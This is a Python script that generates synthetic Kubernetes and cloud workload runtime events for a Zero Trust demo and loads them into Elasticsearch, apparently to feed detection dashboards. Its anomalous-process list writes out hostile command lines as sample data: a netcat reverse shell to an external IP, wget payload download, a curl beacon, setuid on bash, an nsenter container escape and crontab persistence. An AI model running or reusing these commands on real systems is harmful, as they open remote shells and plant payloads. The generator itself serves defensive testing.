#!/usr/bin/env python3
"""Zero Trust Demo — Workload (container / cloud) event generator.

Generates Kubernetes pod / container runtime events, cloud workload logs,
privilege change alerts, and simulated container escape / runtime anomalies.
"""

from __future__ import annotations

import argparse
import asyncio
import os
import random
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any

from elasticsearch import AsyncElasticsearch
from elasticsearch.helpers import async_bulk
from faker import Faker

fake = Faker()
random.seed()

# ---------------------------------------------------------------------------
# Data pools
# ---------------------------------------------------------------------------
CLOUD_PROVIDERS = ["aws", "gcp", "azure"]
CLOUD_CONFIGS = {
    "aws": {
        "regions": ["us-east-1", "us-west-2", "eu-west-1", "ap-southeast-1"],
        "azs_suffix": ["a", "b", "c"],
    },
    "gcp": {
        "regions": ["us-central1", "europe-west1", "asia-east1"],
        "azs_suffix": ["a", "b", "c"],
    },
    "azure": {
        "regions": ["eastus", "westeurope", "southeastasia"],
        "azs_suffix": ["1", "2", "3"],
    },
}

NAMESPACES = [
    "default", "kube-system", "production", "staging",
    "monitoring", "ingress-nginx", "data-plane", "auth",
]

CONTAINER_IMAGES = [
    {"name": "corp/auth-service", "tag": "v2.3.1"},
    {"name": "corp/data-api", "tag": "v1.8.0"},
    {"name": "corp/worker", "tag": "v3.0.2"},
    {"name": "nginx", "tag": "1.25-alpine"},
    {"name": "postgres", "tag": "15.4"},
    {"name": "redis", "tag": "7.2-alpine"},
    {"name": "corp/report-gen", "tag": "v1.2.0"},
    {"name": "corp/ml-inference", "tag": "v0.9.5"},
    # Suspicious images for anomalous events:
    {"name": "alpine", "tag": "latest"},
    {"name": "busybox", "tag": "latest"},
]

# Normal workload processes
NORMAL_PROCESSES = [
    {"name": "node", "exe": "/usr/local/bin/node"},
    {"name": "python3", "exe": "/usr/bin/python3"},
    {"name": "java", "exe": "/usr/lib/jvm/java-17/bin/java"},
    {"name": "nginx", "exe": "/usr/sbin/nginx"},
    {"name": "postgres", "exe": "/usr/lib/postgresql/15/bin/postgres"},
    {"name": "redis-server", "exe": "/usr/bin/redis-server"},
    {"name": "gunicorn", "exe": "/usr/local/bin/gunicorn"},
]

# Suspicious / anomalous processes
ANOMALOUS_PROCESSES = [
    {"name": "curl", "exe": "/usr/bin/curl", "cmd": "curl http://185.220.101.45/beacon"},
    {"name": "wget", "exe": "/usr/bin/wget", "cmd": "wget -q http://45.142.212.10/payload -O /tmp/p"},
    {"name": "nc", "exe": "/usr/bin/nc", "cmd": "nc -e /bin/sh 185.220.101.45 4444"},
    {"name": "chmod", "exe": "/usr/bin/chmod", "cmd": "chmod 4755 /bin/bash"},
    {"name": "nsenter", "exe": "/usr/bin/nsenter", "cmd": "nsenter --target 1 --mount --uts --ipc --net --pid"},
    {"name": "crontab", "exe": "/usr/bin/crontab", "cmd": "crontab -l | { cat; echo '@reboot /tmp/p'; } | crontab -"},
    {"name": "python3", "exe": "/usr/bin/python3", "cmd": "python3 -c \"import pty; pty.spawn('/bin/bash')\""},
]

ACTIONS = [
    "process-start", "container-start", "container-stop",
    "privilege-change", "anomaly-detected", "runtime-alert",
    "image-pull", "pod-scheduled", "network-policy-violation",
]
ACTION_WEIGHTS = [30, 20, 10, 8, 12, 10, 5, 4, 1]
ACTION_WEIGHTS_ANOMALOUS = [5, 5, 5, 25, 30, 20, 2, 2, 6]


def _ts(days_back: int = 30) -> str:
    delta = timedelta(seconds=random.uniform(0, days_back * 86400))
    return (datetime.now(timezone.utc) - delta).strftime("%Y-%m-%dT%H:%M:%S.000Z")


def _build_event() -> dict[str, Any]:
    is_anomalous = random.random() < 0.15
    provider = random.choice(CLOUD_PROVIDERS)
    cfg = CLOUD_CONFIGS[provider]
    region = random.choice(cfg["regions"])
    az = region + random.choice(cfg["azs_suffix"])
    namespace = random.choice(NAMESPACES)

    # Choose image — anomalous events more likely to use generic images
    if is_anomalous and random.random() < 0.4:
        image = random.choice(CONTAINER_IMAGES[-2:])  # alpine / busybox
    else:
        image = random.choice(CONTAINER_IMAGES[:-2])

    container_id = fake.sha1()[:12]
    pod_name = f"{image['name'].split('/')[-1]}-{fake.bothify('??###')}"
    node_name = f"node-{random.randint(1, 20):02d}.{region}.internal"

    # Action
    if is_anomalous:
        action = random.choices(ACTIONS, weights=ACTION_WEIGHTS_ANOMALOUS, k=1)[0]
    else:
        action = random.choices(ACTIONS, weights=ACTION_WEIGHTS, k=1)[0]

    # Process
    if is_anomalous and action in ("process-start", "anomaly-detected", "runtime-alert"):
        proc_raw = random.choice(ANOMALOUS_PROCESSES)
        process = {
            "name": proc_raw["name"],
            "pid": random.randint(1000, 65535),
            "executable": proc_raw["exe"],
            "command_line": proc_raw.get("cmd", proc_raw["exe"]),
            "parent": {"name": "containerd-shim", "pid": random.randint(100, 999)},
        }
    else:
        proc_raw = random.choice(NORMAL_PROCESSES)
        process = {
            "name": proc_raw["name"],
            "pid": random.randint(1000, 65535),
            "executable": proc_raw["exe"],
            "command_line": proc_raw["exe"],
            "parent": {"name": "containerd-shim", "pid": random.randint(100, 999)},
        }

    outcome = "failure" if (is_anomalous and random.random() < 0.3) else "success"

    # Risk
    risk = 10.0
    if is_anomalous:
        risk += random.uniform(30, 55)
    if action in ("privilege-change", "anomaly-detected", "runtime-alert"):
        risk += random.uniform(15, 30)
    if namespace == "kube-system":
        risk += random.uniform(10, 20)
    if image["name"] in ("alpine", "busybox"):
        risk += random.uniform(5, 15)
    risk_score = round(min(100.0, risk + random.uniform(-5, 5)), 2)

    # User (for privilege changes)
    user = None
    if action == "privilege-change":
        user = {
            "name": random.choice(["root", "nobody", "www-data", "ubuntu", "ec2-user"]),
            "id": "0" if random.random() < 0.5 else str(random.randint(1000, 9999)),
        }

    event: dict[str, Any] = {
        "@timestamp": _ts(),
        "event": {
            "category": ["process"],
            "type": ["start" if "start" in action else "info"],
            "action": action,
            "outcome": outcome,
            "id": str(uuid.uuid4()),
            "severity": 1 if risk_score < 30 else (2 if risk_score < 60 else 3),
            "dataset": "zero_trust.workload",
            "module": "zero_trust",
        },
        "container": {
            "id": container_id,
            "name": pod_name,
            "runtime": "containerd",
            "image": {
                "name": image["name"],
                "tag": image["tag"],
            },
        },
        "orchestrator": {
            "cluster": {"name": f"{provider}-prod-cluster"},
            "namespace": namespace,
            "resource": {
                "name": pod_name,
                "type": "pod",
            },
            "type": "kubernetes",
        },
        "process": process,
        "host": {
            "name": node_name,
            "hostname": node_name,
            "type": "cloud-vm",
        },
        "cloud": {
            "provider": provider,
            "region": region,
            "availability_zone": az,
            "account": {"id": fake.bothify("##########")},
        },
        "risk_score": risk_score,
        "tags": ["zero-trust", "workload", provider]
        + (["anomaly", "runtime-threat"] if is_anomalous else []),
        "message": (
            f"[{namespace}/{pod_name}] {action}: {process['name']} "
            f"(pid={process['pid']}) — {outcome}"
        ),
    }

    if user:
        event["user"] = user

    return event


async def generate(es: AsyncElasticsearch, index: str, num_records: int) -> None:
    async def _actions():
        for _ in range(num_records):
            yield {"_index": index, "_source": _build_event()}

    print(f"  Indexing {num_records:,} workload events → {index}")
    ok, errors = await async_bulk(es, _actions(), chunk_size=200, raise_on_error=False)
    print(f"  ✓ {ok:,} indexed" + (f", {len(errors)} errors" if errors else ""))


async def main(argv: list[str] | None = None) -> None:
    parser = argparse.ArgumentParser(description="Generate Zero Trust workload events")
    parser.add_argument("--es-url", default=None)
    parser.add_argument("--api-key", default=None)
    parser.add_argument("--num-records", type=int, default=1000)
    parser.add_argument("--index-prefix", default="zt-demo")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args(argv)

    es_url = args.es_url or os.environ.get("ES_URL", "http://localhost:9200")
    api_key = args.api_key or os.environ.get("ES_API_KEY")

    es = AsyncElasticsearch(
        hosts=[es_url], api_key=api_key,
        verify_certs=not args.no_verify_ssl, ssl_show_warn=False,
    )
    try:
        await generate(es, f"{args.index_prefix}-workload", args.num_records)
    finally:
        await es.close()


if __name__ == "__main__":
    asyncio.run(main())
